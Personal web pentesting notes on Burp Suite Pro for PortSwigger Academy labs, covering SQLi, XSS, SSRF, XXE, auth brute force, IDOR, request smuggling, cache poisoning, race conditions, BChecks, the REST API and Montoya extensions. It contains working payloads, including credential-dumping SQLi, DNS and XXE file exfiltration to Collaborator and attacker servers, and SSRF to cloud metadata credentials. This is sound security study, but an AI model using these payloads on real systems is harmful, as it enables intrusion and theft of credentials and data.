# Advanced Burp Suite Pro Cyber Security Notes

By Md Esrafil Hossen — Cybersecurity Professional, Founder & CEO, Synvora IT

![Advanced Burp Suite Pro Cyber Security Notes](../assets/burp-suite-pro-banner.png)

I work in Burp Suite Professional. I used the Pro subscription before, it has expired for now, and I will renew it in January when I start cybersecurity work again. These are my working notes, gathered from the best professional research I could find: PortSwigger research by James Kettle, PortSwigger Web Security Academy, HackTricks, and professional pentest blogs. Only test applications you own or have written permission to test. Every technique here is written for a legal practice target: PortSwigger Web Security Academy labs at portswigger.net/web-security, which are free and legal to attack, and DVGA for GraphQL.

## How I run a Burp test

When I get a target for a test, I work in this order and I do not skip steps.

```
Map first (crawl, browse every flow, import the API definition, check the site map)
  → Scope:  Target > Scope, drop all out-of-scope requests
  → Scan:   crawl and audit with a recorded login, tuned insertion points
  → Confirm: every Scanner finding replayed by hand in Repeater
  → Go deeper: Collaborator for blind issues, Intruder for parameters,
               Autorize for access control, Param Miner for hidden parameters
  → Business logic: IDs, prices, quantities, roles, state changes
  → Report: request, response, impact, fix — a finding without a fix is half the work
```

Why this order: a scan that never saw a page cannot test it, and a finding I cannot reproduce is not a finding. The Scanner finds candidates. I find vulnerabilities.

## 1. SQL injection, hands-on: UNION attack, full walkthrough

Lab: "SQL injection UNION attack, retrieving data from other tables".

```
1. Open the lab, Proxy on, click a category.
   GET /filter?category=Gifts HTTP/2
2. Send to Repeater. Change the category to Gifts' (one single quote). Send.
   Database error, or the products disappear = injectable.
3. Find the column count:
   Gifts' ORDER BY 1--   (works)
   Gifts' ORDER BY 2--   (works)
   Gifts' ORDER BY 3--   (error)  → 2 columns
4. Find the text column:
   Gifts' UNION SELECT 'abc', NULL--
   Gifts' UNION SELECT NULL, 'abc'--
5. Pull the data:
   Gifts' UNION SELECT username, password FROM users--
6. Log in with the administrator credentials you just read.
```

The payloads in order: `'`, `' ORDER BY 1--`, `' ORDER BY 2--`, `' UNION SELECT NULL, NULL--`, `' UNION SELECT 'abc', NULL--`, `' UNION SELECT username, password FROM users--`. I never skip the column count, because a UNION with the wrong number of columns fails silently and wastes an hour.

## 2. SQL injection, hands-on: blind SQLi with Intruder and Collaborator

Lab: "Blind SQL injection with conditional responses" and "Blind SQL injection with time delays".

```
Conditional (boolean) blind:
  TrackingId=abc' AND '1'='1     → page loads normally
  TrackingId=abc' AND '1'='2     → page changes
  That difference is your true/false signal.

Confirm one letter at a time:
  TrackingId=abc' AND (SELECT SUBSTRING(username,1,1) FROM users LIMIT 1)='a
  Change a → b → c until the page loads normally. That is the first letter.

Automate it with Intruder:
  Position on the letter §a§, Sniper, Simple list a-z, 0-9, _, -
  Grep Match: a string that only appears on the true page, e.g. Welcome back
  Sort by the grep match. The matching letters spell the answer.

Time-based blind (no visible difference at all):
  PostgreSQL:  TrackingId=abc' AND (SELECT pg_sleep(10))--
  SQL Server:  TrackingId=abc'; WAITFOR DELAY '0:0:10'--
  MySQL:       TrackingId=abc' AND SLEEP(10)--
  A 10 second delay means the query ran. Confirm with pg_sleep(0) first for the baseline.

DNS exfiltration with Collaborator:
  MySQL:   TrackingId=abc' AND (SELECT LOAD_FILE('\\\\COLLABORATOR-ID.burpcollaborator.net\\x'))--
  MSSQL:   TrackingId=abc'; EXEC master..xp_dirtree '\\COLLABORATOR-ID.burpcollaborator.net\x'--
```

## 3. Cross-site scripting, hands-on: reflected, stored, DOM, blind

```
My first three payloads, in order:
  <script>alert(1)</script>
  "><svg onload=alert(1)>
  '"><img src=x onerror=alert(1)>
The one that works tells me which context I am in.

Reflected XSS:
  Search for test, it reflects in the page. Send to Repeater, replace test
  with "><svg onload=alert(1)>. Alert box = confirmed.

Stored XSS:
  Post a comment with <img src=x onerror=alert(1)>. Load the page again.
  Alert fires when the comment is displayed = stored. Stored is worth more
  than reflected, because it fires for every visitor, including admins.

DOM XSS:
  Read the page source, find the sink. document.write(location.search) →
  put the payload in the URL. innerHTML with location.hash → put it after #.

Blind XSS with Collaborator:
  "><img src=x onerror=this.src='https://COLLABORATOR-ID.burpcollaborator.net/x'>
  Put it in every stored field: comments, profile names, support tickets.
  An HTTP hit from the admin's browser = stored XSS without ever seeing
  the admin panel. Poll Collaborator after every run, hits arrive minutes later.
```

Confirm every XSS in the real browser, not only in Repeater. Repeater shows the response contains the payload. The browser shows it actually executes. Both are required before I write it up.

## 4. SSRF, hands-on: Collaborator proof, then internal metadata

```
1. Find a parameter that fetches a URL: stock check, image URL, webhook,
   PDF generator, file import. Send to Repeater.
2. Replace the URL with http://COLLABORATOR-ID.burpcollaborator.net
   A DNS or HTTP hit = SSRF, confirmed.
3. Test internal addresses:
   http://169.254.169.254/latest/meta-data/
   http://169.254.169.254/latest/meta-data/iam/security-credentials/
   http://169.254.169.254/latest/meta-data/iam/security-credentials/<role>
   The last one returns temporary cloud credentials. That is the impact.
4. Test the local server:
   http://localhost/admin
   http://127.0.0.1:8080
   http://192.168.0.1
5. Filters, if http:// is blocked:
   http://2130706433/          (decimal IP for 127.0.0.1)
   http://0x7f000001/          (hex)
   http://0177.0.0.1/          (octal)
   A redirect on a server I control that points to the internal address.
```

## 5. XXE, hands-on: exact payloads

```
Classic XXE, file read:
<?xml version="1.0"?>
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>
<stockCheck><productId>&xxe;</productId></stockCheck>

Blind XXE, detection:
<?xml version="1.0"?>
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "http://COLLABORATOR-ID.burpcollaborator.net">]>
<stockCheck><productId>&xxe;</productId></stockCheck>
A Collaborator hit proves the parser fetched my URL.

Blind XXE, exfiltrate the file (external DTD on my server):
<!ENTITY % file SYSTEM "file:///etc/passwd">
<!ENTITY % eval "<!ENTITY exfil SYSTEM 'http://COLLABORATOR-ID.burpcollaborator.net/?x=%file;'>">
%eval;
Then send:
<?xml version="1.0"?>
<!DOCTYPE foo [<!ENTITY % xxe SYSTEM "http://MY-SERVER/xxe.dtd">%xxe;]>
<stockCheck><productId>&exfil;</productId></stockCheck>
The file contents arrive in the Collaborator hit URL.
```

Test the parser first with a harmless entity before the real attack, so I know whether external entities are enabled at all.

## 6. Authentication attacks, hands-on

```
Username enumeration:
  Login request → Intruder, position on username §carlos§, Simple list.
  Grep Match: Invalid username
  Responses WITHOUT that string are valid usernames — the app says
  "Invalid password" for a real user and "Invalid username" for a fake one.
  Even a one-word difference, or a different response length, is enough.

Password brute force:
  Login request → Intruder, Sniper, position on password §password§.
  Payload: Simple list (lab list, or rockyou.txt top 1000).
  Grep Match: Incorrect password
  The one response without that string is the correct password.
  Resource pool: 1 concurrent request if the app locks accounts, 10 if not.
  A 302 redirect after login = success. 200 + error message = failure.

Brute force through password change:
  When login is rate limited but the change function is not, test the
  change-password request the same way, position on current-password.

2FA brute force:
  Send the 2FA submission to Intruder, position on code §0000§.
  Payload type Numbers, 0000 to 9999, step 1, 4 digits, zero-padded.
  Grep Match for the success string. No rate limit = all 10,000 requests
  take minutes in Pro.

IP block bypass:
  Add header X-Forwarded-For: 1.2.3.4, a different value per request
  (Intruder, Numbers on the last octet). If the app trusts that header,
  every request looks like a new IP and the block never triggers.
```

## 7. Access control, hands-on: IDOR and privilege escalation

Two accounts, always. A low-privilege account and a high-privilege account, both sessions in Burp. Every access control test compares the two.

```
IDOR:
  GET /my-account?id=123 → change to id=124 in Repeater.
  Another user's data = IDOR.
  Automate: Intruder, position §123§, Numbers 1 to 1000.
  Sort by length. The odd ones out are other users.

Unpredictable IDs (GUIDs):
  I cannot guess them. I find them in the app's own pages: other users'
  posts, comments, API responses, JavaScript files. Copy and test the same way.

Role parameter:
  role=user → role=admin, or cookie Admin=false → Admin=true.
  Test every parameter and cookie that mentions a role, and test REMOVING
  the parameter entirely — some apps default to admin when it is missing.

Autorize (exact setup):
  1. Jython standalone JAR configured (Extensions → Options → Python Environment).
  2. Install Autorize from the BApp Store.
  3. Log in as low-priv in a private window, copy its session cookie.
  4. Autorize tab → Configuration → paste the cookie into
     "Insert injected header here".
  5. Check "Check unauthenticated" and "Intercept requests from Repeater".
  6. Click "Intercept is off" to start. Browse as the high-priv user.
  7. Autorize replays each request 3 ways (original / low-priv / unauthenticated).
     Bypassed! (red) = finding. Enforced! (green) = safe.
     Is enforced??? (yellow) = configure an Enforcement Detector.
  8. Confirm each red row by hand in Repeater before writing it up.

URL guessing:
  /admin, /administrator, /admin-panel — test them with a low-priv session.
  A 200 response on /admin as a normal user is a finding.
```

## 8. HTTP request smuggling: CL.TE, TE.CL, desync

This is James Kettle's research, the deepest Burp topic there is. A front-end server and a back-end server disagree about where one request ends and the next begins. The smuggled request gets prepended to the next victim's request on the shared back-end connection. Impact: bypass front-end security controls, poison caches, steal credentials, reach internal APIs.

```
Detection — timing technique (safe, near-zero collateral damage):

CL.TE probe (front-end uses Content-Length, back-end uses Transfer-Encoding):
POST / HTTP/1.1
Host: vulnerable-website.com
Transfer-Encoding: chunked
Content-Length: 4

1
A
X

The front-end forwards only the 4 bytes covered by Content-Length.
The back-end reads chunk size 1, chunk A, then waits for the next chunk
size — X never arrives, so the connection hangs. Timeout = likely CL.TE.

TE.CL probe (front-end uses Transfer-Encoding, back-end uses Content-Length):
POST / HTTP/1.1
Host: vulnerable-website.com
Transfer-Encoding: chunked
Content-Length: 6

0
X

The front-end sees the terminating 0 chunk and forwards only part.
The back-end expects 6 bytes and waits. Timeout = likely TE.CL.

ORDER RULE: always run the CL.TE test FIRST. The TE.CL test will poison
the back-end socket if the target is actually CL.TE-vulnerable, harming
other users. Only run TE.CL if CL.TE was negative.
```

TE obfuscations — one server recognises the header, the other does not:

```
Transfer-Encoding: xchunked
Transfer-Encoding : chunked
Transfer-Encoding: chunked
Transfer-Encoding: x
Transfer-Encoding:[tab]chunked
Transfer-Encoding: chunked
X: X[\n]Transfer-Encoding: chunked
Transfer-Encoding[\n]: chunked
```

Plus duplicate `Transfer-Encoding` headers, vertical whitespace, and chunk-size extensions. RFC 2616 says if both headers are present, Content-Length MUST be ignored — many servers do not obey this, and that is the whole vulnerability.

```
Confirmation — differential responses:

CL.TE confirmation (target POST /search, body q=smuggling):
POST /search HTTP/1.1
Host: example.com
Content-Type: application/x-www-form-urlencoded
Content-Length: 53
Transfer-Encoding: zchunked

11
=x&q=smuggling&x=
0

GET /404 HTTP/1.1
Foo: b

Then send the normal victim request (POST /search, q=smuggling).
If the victim request gets a 404, the smuggled GET /404 hit it.
Socket poisoning confirmed.

The "G" prefix test (quick manual check in Repeater):
Prepend a single G to a request. If the back-end returns
"Unrecognized method GPOST", the prefix landed — smuggling works.
In Repeater, UNCHECK "Update Content-Length" first, otherwise Burp
"fixes" the length and destroys the attack.

Automated: Burp extension HTTP Request Smuggler (Kettle, BApp Store).
Right-click a request → Launch Smuggle probe → timeout 3s → check
Dashboard for flagged issues → use the poc: proof-of-concept attacks.
Burp Scanner's core engine now also runs these timing checks automatically.
```

Exploit chains from Kettle's real cases: header disclosure (smuggle a request whose reflected parameter contains the victim's request, read hidden front-end headers); internal API access (change the smuggled Host header to reach internal systems); credential theft (smuggle a profile-edit request so the victim's full request gets saved onto the attacker's profile); upgrading reflected XSS to mass exploitation; 307 redirect credential theft (victim's browser re-POSTs a plaintext password to the attacker's site); cache poisoning via smuggling with Turbo Intruder; Web Cache Deception++ (smuggle `GET /account/settings` as the prefix for a victim's static file request, so account details get cached under the static URL).

Safety rules: target staging servers where possible; use cachebusters on victim requests; send victim requests as fast as possible via Turbo Intruder; craft prefixes that trigger anti-caching headers. 2026 reality: modern proxies are increasingly RFC 9112-strict, so classic CL.TE/TE.CL is not universally exploitable any more. Fingerprint the front-end first; HTTP/2-downgrade smuggling (H2.CL / H2.TE) is now the dominant vector against CDN-fronted targets.

## 9. Web cache poisoning and web cache deception

The cache key is usually Host + path + query string. Any input the application uses but the cache ignores is an **unkeyed input**, and that is a poisoning candidate.

```
Kettle's methodology:
  1. Detect unkeyed inputs — Param Miner: right-click request →
     Guess headers / Guess cookies / Guess params.
  2. Explore what the input does to the response.
  3. Inject a payload into the cache (cachebuster first, so you do not
     poison real users during testing).
  4. Map cache rules — which responses get cached, TTL, Vary behaviour.
  5. Find the target page to poison.

Unkeyed header — X-Forwarded-Host:
  1. Capture GET / in Burp, send to Repeater.
  2. Add cachebuster: GET /?cb=1234
  3. Add header: X-Forwarded-Host: example.com
  4. Send. The response uses X-Forwarded-Host to build an absolute URL
     for a JavaScript import: /resources/js/tracking.js
  5. Resend. Note X-Cache: hit — the response is now cached.
  6. Put a malicious JS file on your exploit server.
  7. Remove the cachebuster, set X-Forwarded-Host: <your-exploit-server-id>
  8. Send. Every visitor now loads your JavaScript.

Unkeyed cookie — reflected XSS in cache:
  Cookie: fehost=TEST12"-alert(1)-"TEST12
  The cached response now carries the XSS to every visitor.

Unkeyed query string (utm_content):
  GET /?utm_content='/><script>alert(1)</script>
  If utm_content is excluded from the cache key but reflected in the
  response, the poisoned response is cached and reflected XSS becomes
  stored XSS. Confirm the parameter is unkeyed first: change its value
  and check you still get X-Cache: hit.

Parameter cloaking (; delimiter):
  Rails treats both & and ; as parameter delimiters; most caches treat ;
  as part of the value. ?utm_content=abc;callback=alert(1) — the cache
  sees one utm_content parameter, the application sees two.
  Param Miner automates this: right-click → Param Miner →
  rails param cloaking scan.

Fat GET:
  A GET request with a body. If the body is unkeyed but reflected, put
  the payload in the body. Param Miner has a "fat GET" scan for this.

Cache key injection:
  GET /js/localize.js?lang=en?utm_content=z&cors=1&x=1 HTTP/1.1
  Origin: x%0d%0aContent-Length:%208%0d%0a%0d%0aalert(1)$$$$
  Then:
  GET /login?lang=en?utm_content=x%26cors=1%26x=1$$Origin=x%250d%250aContent-Length:%208%250d%250a%250d%250aalert(1)$$%23 HTTP/1.1
  Result: /login?lang=en is poisoned with the XSS payload.

How to CONFIRM a hit (avoid false positives):
  - The unkeyed input must be reflected AND the response must be cached
    and served to a different client.
  - Do a clean follow-up request WITHOUT the malicious header/param —
    the poisoned content must still be returned, with X-Cache: HIT /
    CF-Cache-Status: HIT / growing Age.
  - DYNAMIC / MISS / BYPASS = not cached = no finding.
  - Check the Vary header and TTL (max-age / s-maxage) for the window.
  - Always use a cachebuster during discovery, remove it only to prove
    real shared-cache impact.
```

Web cache deception — path delimiters (PortSwigger Academy lab):

```
1. Log in as wiener:peter. GET /my-account returns your API key.
2. Send GET /my-account to Intruder, Sniper, payload position /my-account§§abc
3. Payload list: delimiter characters ( ; ? . ! %00 etc.)
4. Payload encoding: DESELECT "URL-encode these characters".
5. Start attack. Sort by status: ";" and "?" return 200 with your API key,
   everything else returns 404. The origin uses ";" and "?" as delimiters.
6. In Repeater: /my-account?abc.js → no caching evidence (cache also
   uses "?" as a delimiter).
7. Try /my-account;abc.js → first response X-Cache: miss, resend → X-Cache: hit.
   The cache does NOT treat ";" as a delimiter but caches by the .js extension.
8. Exploit: host a page on the exploit server that redirects victim "carlos" to
   https://YOUR-LAB-ID.web-security-academy.net/my-account;UNIQUE.js
   (unique string so the cache creates a fresh key). Carlos's account details
   get cached under the .js URL; fetch it unauthenticated to read them.
```

Delimiters per framework: `;` = matrix parameters in Java Spring, `.` = response format in Ruby on Rails, `%00` = null-byte terminator in OpenLiteSpeed. Also test encoded forms (`%3B`, `%3F`, `%23`) — origin and cache often decode differently. Kettle's follow-up, "Web Cache Entanglement", targets the Host header and request line themselves: caches that strip the port from Host, URL-decode the path, or drop query parameters.

## 10. Race conditions and single-packet attacks with Turbo Intruder

A race condition exploits the gap between a security check and the protected action. Classic use: redeem a gift card or discount code multiple times, withdraw more than the balance, bypass rate limits. Kettle's 2023 research shows the real potential is far bigger: every HTTP request passes through fleeting hidden sub-states (often ~1 ms), and hitting a second request inside that window breaks business logic — email verification hijack, privilege escalation, invitation hijack.

```
The single-packet attack:
  Problem: network jitter (several ms) makes it nearly impossible to land
  two requests inside a ~1 ms race window.
  Solution: HTTP/2 multiplexing — pre-send all requests with the final byte
  withheld, then flush all final frames in ONE TCP packet. 20-30 requests
  arrive simultaneously regardless of jitter.

  Benchmark (Melbourne → Dublin, 17,000 km, batches of 20):
    Last-byte sync:      median spread 4 ms,   std deviation 3 ms
    Single-packet attack: median spread 1 ms,  std deviation 0.3 ms
  Single-packet is 4-10x more effective. One real vulnerability took
  ~30 seconds with it vs over 2 hours with last-byte sync.

Turbo Intruder — official single-packet script (HTTP/2 target):
```python
def queueRequests(target, wordlists):
    engine = RequestEngine(endpoint=target.endpoint,
                           concurrentConnections=1,
                           engine=Engine.BURP2)

    for i in range(20):
        engine.queue(target.req, gate='race1')

    engine.openGate('race1')

def handleResponse(req, interesting):
    table.add(req)
```
  Key settings: engine=Engine.BURP2 and concurrentConnections=1 (one
  connection, so all streams multiplex into one packet). Queue all requests
  behind a named gate, then openGate() releases them together.
  For HTTP/1 targets use last-byte sync instead. Burp 2023.9+ Repeater has
  native "Send group in parallel" — no extension needed for limit-overrun tests.
```

Kettle's black-box methodology:

```
1. Predict potential collisions.
   For each object (user, session, order), list every endpoint that writes
   to it or reads it for something important. Three questions rule
   endpoints out:
   - How is state stored? Persistent server-side data is ideal.
     Purely client-side state can be skipped. Session-stored state is
     partially protected.
   - Editing or appending? Editing existing data (changing a primary
     email) has collision potential; appending (adding a second email)
     usually only allows limit-overrun.
   - What is the operation keyed on? Both operations must use the same key
     (same userid, same sessionid, same token).

2. Probe for clues.
   Blend requests hitting all relevant code paths with different values.
   Benchmark normal behaviour first (send sequentially, seconds apart).
   Then fire the whole blend at once with the single-packet attack.
   Look for ANY deviation: changed response, different email contents,
   session changes. Watch request time — suspiciously FAST means work was
   handed to another thread (high vulnerability chance); suspiciously SLOW
   means locking. Note: PHP locks on sessionid by default — use a separate
   session per request in the batch or they will serialize.

3. Prove the concept.
   Drop to exactly 2 requests (early pairs can trigger the vulnerable
   state, later ones overwrite it). Retry repeatedly or automate.
   Escalate: each race is a structural weakness — in one case Kettle ended
   with different endpoints disagreeing about his email address, which
   unlocked invitation hijack + OpenID account takeover.
```

Real cases (all GitLab): object masking limit-overrun (6 identical invitation requests, single-packet gave 2 emails instead of 1); multi-endpoint email verification hijack (verify-email and change-email together, with a 90 ms delay on the confirmation); single-endpoint email change (two change-email requests simultaneously, confirmation email arrived addressed to test2 but with test1's body and a valid token — submitting both validated the victim's address on the attacker's account).

## 11. BChecks: custom scan checks

BChecks are custom scan checks written in a small scripting language (BSL, `language: v2-beta`), like Nuclei templates for Burp Scanner. They run as part of Crawl and Audit, can be passive (no new requests) or active (send requests), and report findings as normal Burp issues. Extensions → BChecks → New → Blank BCheck. Validate offline with PortSwigger's `BCheckChecker` jar before running.

```
Structure:
  metadata:        # language, name, description, author, tags
  define:          # constants
  run for each:    # arrays — the check runs once per element
  given ... then   # trigger: response | host | path | request | insertion point
      send request / send payload
      if ... then
          report issue:   # severity: info|low|medium|high
                          # confidence: certain|firm|tentative

Example 1 — passive check: X-Powered-By header leak:
```yaml
metadata:
    language: v2-beta
    name: "X-Powered-By detected"
    description: "A simple example of passive scanning"
    author: "ret0x2A"
    tags: "passive", "headers"

define:
    x_header = "X-Powered-By"
    problem = ` Found {x_header}; potential technology leak `

given response then
    if {x_header} in {latest.response.headers} then
        report issue:
            severity: info
            confidence: firm
            detail: {problem}
    end if
```

Example 2 — active check: find .gitignore / .svn on every path:
```yaml
metadata:
    language: v2-beta
    name: "Many files in all paths"
    description: "Example: searching for multiple files "
    author: "ret0x2A"

define:
    success_status = "200"

run for each:
    potential_path = ".gitignore", ".svn"
    adding = "1", "2", "3"

given path then
    if {latest.request.url.path} matches "/$" then
        send request called check:
            method: "GET"
            appending path: {potential_path}
            appending headers:
                "Bchecker": `example_{adding}`

        if {check.response.status_code} is {success_status} then
            send request called trash:
                method: "GET"
                appending path: {random_str(15)}

            if {trash} differs from {check} then
                report issue and continue:
                    severity: high
                    confidence: certain
                    detail: `File found {potential_path}.`
                    remediation: "Never leave anything anywhere"
            end if
        end if
    end if
```
  Key techniques: run for each arrays multiply (2 filenames x 3 header
  values = 6 checks per path); the trash request with random_str(15) +
  differs from kills false positives from apps that return 200 for
  everything; the /$ path guard stops Burp appending to robots.txt;
  base holds the first request to the path, latest holds the most recent.

Example 3 — backup files via extension replacement:
```yaml
run for each:
    wl = "~", ".old", ".bak", ".backup"

given path then
    if not({base.response.status_code} is "404") then
        if {base.request.url.path} matches "\.php$" then
            send request called check:
                replacing path: {regex_replace({base.request.url.path}, "(.*)\.php$", `$1{wl}`)}

            if {check.response.status_code} is "200" then
                send request called trash:
                    method: "GET"
                    replacing path: {regex_replace({base.request.url.path}, "(.*)\.php$", `$1{random_str(15)}`)}

                if {trash} differs from {check} then
                    report issue and continue:
                        severity: low
                        confidence: firm
                        detail: `Backup found at the path {check.request.url}`
                        remediation: "Always delete backups"
                end if
            end if
        end if
    end if
```
  appending adds to the path, replacing swaps part of it (regex supported),
  removing deletes it — all work on path, headers, queries, method, body.

Example 4 — out-of-band SQL injection with Collaborator:
```yaml
metadata:
    language: v2-beta
    name: "OOB SQL Injection"
    description: ""
    author: "ret0x2A"

run for each:
    payload =
`TrackingId={random_str(5)}'+UNION+SELECT+EXTRACTVALUE(xmltype('<%3fxml+version%3d"1.0"+encoding%3d"UTF-8"%3f><!DOCTYPE+root+[+<!ENTITY+%25+remote+SYSTEM+"http%3a//'||(SELECT+'{random_str(5)}'+FROM+dual)||'.{generate_collaborator_address()}/">+%25remote%3b]>'),'/l')+FROM+dual--;`

given cookie insertion point then
    if {latest.request.headers} matches "TrackingId.*" then
        send request called check:
            replacing headers:
                "Cookie": {payload}

        if any interactions then
            report issue:
                severity: high
                confidence: certain
                detail: `Found OOB SQL Injection`
        end if
    end if
```
  generate_collaborator_address() mints a fresh Collaborator subdomain per
  request; if any interactions then checks for callbacks.
  GOTCHA: send payload URL-encodes the payload and breaks it — for OOB
  payloads you must use send request, which delivers it raw.
  Use {insertion_point_base_value} to preserve the original parameter
  value instead of overwriting it.

Running and debugging BChecks:
  New Crawl and Audit → custom scan configuration → Issues Reported →
  "Select individual issues" → uncheck everything except
  "BCheck generated issue".
  Debugging: right-click any request → "Send to BChecks editor".
  There is no variable logging or breakpoints; trick: move variables into
  a request header/body to inspect them in the log.
  Validate syntax offline: java -jar BCheckChecker-1.9.jar
```

## 12. Burp REST API: headless scans and CI

Burp Suite Professional exposes a local embedded HTTP server (default port **1337**) that starts crawl-and-audit scans, polls status, and pulls issues and reports without opening the GUI. Use it to scan dozens of in-scope hosts from a harness, or to gate CI/CD builds on new high-severity issues.

```
Enabling it:
  Settings → Suite → REST API → check Service running →
  set URL/port (default http://127.0.0.1:1337) → create an API key.
  Interactive API docs live at [BURP_REST_API_BASE]/[API_KEY].

Endpoints (v0.1):
  GET  /v0.1/knowledge_base/issue_definitions   all issue definitions
  POST /v0.1/scan                              start scan, body {"urls": [...]}
  GET  /v0.1/scan                              list scans
  GET  /v0.1/scan/{task_id}                    progress + results
  DELETE /v0.1/scan/{task_id}                  cancel scan
  GET  /v0.1/scan/{task_id}/issues             issues found
  POST /v0.1/scan/{task_id}/report             stream a report

  This is the Professional local REST API (v0.1, port 1337).
  Burp Suite Enterprise/DAST has a DIFFERENT API (GraphQL-first,
  /api/v1/scans). Do not mix them — several blogs conflate the two.

Headless launch + full curl flow:
```bash
java -Xmx4g -jar /opt/burpsuite_pro.jar --headless \
  --config-file /etc/burp/rest_config.json \
  --project-file engagement.burp --rest-api-port 1337 &

SCAN_ID=$(curl -s -X POST http://127.0.0.1:1337/v0.1/scan \
  -H 'Content-Type: application/json' \
  -d '{"urls":["https://app.example.com"],"scan_configurations":[{"name":"Crawl and Audit - Lightweight"}]}' \
  | jq -r '.task_id')

while true; do
  STATUS=$(curl -s http://127.0.0.1:1337/v0.1/scan/$SCAN_ID | jq -r '.scan_status')
  [ "$STATUS" = "succeeded" ] || [ "$STATUS" = "failed" ] && break
  sleep 15
done

curl -s http://127.0.0.1:1337/v0.1/scan/$SCAN_ID/report \
  -H 'Content-Type: application/json' \
  -d '{"report_type":"HTML"}' -o burp_report.html
```

Scan request body — scope and named configurations:
```json
{
  "scan_configurations": [{ "name": "Crawl and Audit - Balanced" }],
  "scope": { "include": [{ "rule": "https://target.example.com" }] },
  "urls": ["https://target.example.com"]
}
```
  Named configurations: "Crawl and Audit - Lightweight",
  "Crawl and Audit - Balanced", "Crawl strategy - fastest",
  "Crawl strategy - most complete".

Python client (poll + fetch issues):
```python
import requests, time

class BurpScanner:
    def __init__(self, api_url, api_key):
        self.api_url = api_url
        self.headers = {'Authorization': api_key}

    def create_scan(self, target_url):
        payload = {
            'scan_configurations': [{'name': 'Crawl and Audit - Balanced'}],
            'scope': {'include': [{'rule': target_url}]},
            'urls': [target_url]
        }
        response = requests.post(f'{self.api_url}/v0.1/scan', json=payload, headers=self.headers)
        return response.headers.get('Location')

    def get_scan_status(self, scan_id):
        return requests.get(f'{self.api_url}/v0.1/scan/{scan_id}', headers=self.headers).json()

    def get_issues(self, scan_id):
        return requests.get(f'{self.api_url}/v0.1/scan/{scan_id}/issues', headers=self.headers).json()

scanner = BurpScanner('http://burp:1337', 'api-key')
scan_id = scanner.create_scan('https://target.example.com')
while True:
    status = scanner.get_scan_status(scan_id)
    if status['scan_status'] == 'succeeded':
        break
    time.sleep(30)
issues = scanner.get_issues(scan_id)
```

Gotchas:
  - The API has no authentication by default — bind it to 127.0.0.1 and
    never expose port 1337 to untrusted networks. If you create an API key,
    send it as an Authorization header.
  - Forgetting scope in the REST config makes the scanner follow links
    out of scope.
  - Omitting --project-file means scan state is lost on restart.
  - Reports contain full request/response evidence including session
    tokens — treat as sensitive client data.
  - Large apps can exhaust the heap — set -Xmx appropriately.
  - Version prefix: use /v0.1/scan first; if it 404s on an older Burp,
    retry unversioned /scan. The scan id is returned as .task_id in JSON
    or in the Location response header — check both.
```

## 13. Montoya API: writing a custom Burp extension

The old API (`IBurpExtender` / `IBurpExtenderCallbacks`) is the legacy API. Python (Jython) and Ruby (JRuby) extensions use only this legacy API. The **Montoya API** came out in 2022, is **Java-only**, modern and type-safe, and works with Burp 2022.9.5+. New extensions must be Montoya-only.

```
Environment setup (Gradle, IntelliJ IDEA, JDK 17):
```groovy
dependencies {
    implementation 'net.portswigger.burp.extensions:montoya-api:2023.8'
}
jar {
    from {
        configurations.runtimeClasspath.collect { it.isDirectory() ? it : zipTree(it) }
    }
}
```
  Maven (pom.xml):
```xml
<dependencies>
    <dependency>
        <groupId>net.portswigger.burp.extensions</groupId>
        <artifactId>montoya-api</artifactId>
        <version>LATEST</version>
    </dependency>
</dependencies>
```
  Build the JAR: IntelliJ → Project Structure → Artifacts → JAR
  "From modules with dependencies". Build with Ctrl+F9.
  Load it: Extensions → Installed → Add → Java → select the JAR.

Minimal working extension (PortSwigger official tutorial):
```java
import burp.api.montoya.BurpExtension;
import burp.api.montoya.MontoyaApi;
import burp.api.montoya.ui.contextmenu.ContextMenuEvent;
import burp.api.montoya.ui.contextmenu.ContextMenuItemsProvider;
import javax.swing.*;
import java.awt.*;
import java.util.List;

public class Extension implements BurpExtension
{
    @Override
    public void initialize(MontoyaApi montoyaApi)
    {
        // Set the extension's name
        montoyaApi.extension().setName("My first extension");

        // Add a context menu item
        montoyaApi.userInterface().registerContextMenuItemsProvider(new ContextMenuItemsProvider()
        {
            @Override
            public List<Component> provideMenuItems(ContextMenuEvent event)
            {
                JMenuItem menuItem = new JMenuItem("My first context menu");
                menuItem.addActionListener(l -> {
                    montoyaApi.logging().logToOutput("Hello, world!");
                });
                return List.of(menuItem);
            }
        });

        // Add a custom tab
        JPanel panel = new JPanel();
        panel.add(new JLabel("Hello, world!"));
        montoyaApi.userInterface().registerSuiteTab("My extension tab", panel);
    }
}
```
  Output appears under Extensions → Installed → Output tab.

Real example — request delayer (ProxyRequestHandler):
  Problem: an app returned 401 if more than 5 requests arrived
  simultaneously, 200 if slightly delayed. Solution: sleep 1 second
  per request.
```java
package com.marduc812;

import burp.api.montoya.proxy.http.InterceptedRequest;
import burp.api.montoya.proxy.http.ProxyRequestHandler;
import burp.api.montoya.proxy.http.ProxyRequestReceivedAction;
import burp.api.montoya.proxy.http.ProxyRequestToBeSentAction;
import burp.api.montoya.logging.Logging;

public class RequestDelayer implements ProxyRequestHandler {
    Logging logging;

    public RequestDelayer(Logging logging) {
        this.logging = logging;
    }

    @Override
    public ProxyRequestReceivedAction handleRequestReceived(InterceptedRequest interceptedRequest) {
        try {
            Thread.sleep(1000);
        } catch (InterruptedException e) {
            logging.logToError(e);
        }
        return ProxyRequestReceivedAction.doNotIntercept(interceptedRequest);
    }

    @Override
    public ProxyRequestToBeSentAction handleRequestToBeSent(InterceptedRequest interceptedRequest) {
        return ProxyRequestToBeSentAction.continueWith(interceptedRequest);
    }
}
```
  Register in initialize() with:
  api.proxy().registerRequestHandler(new RequestDelayer(logging));
  Verified by the author: time curl through the proxy went from
  0.433s total to 1.356s total after loading the extension.

HttpHandler — modify all traffic:
```java
import burp.api.montoya.http.handler.*;

public class MyFirstExtension implements BurpExtension, HttpHandler {
    @Override
    public void initialize(MontoyaApi api) {
        api.extension().setName("My First Extension");
        api.logging().logToOutput("Your message here");
        api.http().registerHttpHandler(this);
    }

    @Override
    public RequestToBeSentAction handleHttpRequestToBeSent(HttpRequestToBeSent httpRequestToBeSent) {
        HttpRequest request = httpRequestToBeSent.withAddedHeader("New-Header", "Tib3rius");
        return RequestToBeSentAction.continueWith(request);
    }

    @Override
    public ResponseReceivedAction handleHttpResponseReceived(HttpResponseReceived httpResponseReceived) {
        return null;
    }
}
```
  Caveat: modifications made via HttpHandler will not be shown in other
  tools (Proxy History, Repeater) — verify in the Logger tab.

Key Montoya registration calls:
  api.extension().setName(...)              extension name
